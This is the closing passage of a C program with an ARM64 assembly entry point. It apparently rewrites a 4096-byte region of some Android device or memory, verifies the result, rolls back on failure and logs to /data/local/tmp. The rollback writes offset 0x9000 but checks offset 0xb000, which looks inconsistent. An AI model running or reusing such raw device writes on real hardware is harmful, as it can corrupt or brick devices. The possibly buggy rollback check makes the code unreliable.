        static const char ms[] = "VKM_WRITE_VERIFIED_OK\n";
        log_s(ms);
        save_file("/data/local/tmp/vkm_status.txt", ms, sizeof(ms) - 1);
    } else {
        log_s("VKM_VERIFY_FAILED_AUTO_ROLLBACK\n");
        int rwb = dev_rw(1, 0x9000, live_orig);
        static u8 rbchk[4096];
        int rok = (dev_rw(0, 0xb000, rbchk) == 0) && (memcmp(rbchk, live_orig, 4096) == 0);
        log_hex("rollback_write_ok", rwb == 0); log_hex("rollback_verify_exact", rok);
        static const char mr[] = "ROLLBACK_DONE\n";
        save_file("/data/local/tmp/vkm_status.txt", mr, sizeof(mr) - 1);
    }
    log_s("=== VKM_REUSABLE EXITING CLEANLY (no reboot) ===\n");
    return 0;
}

__asm__(".global _start\n_start:\n mov x0, #0\n bl main_entry\n mov x8, #94\n mov x0, #0\n svc #0\n");
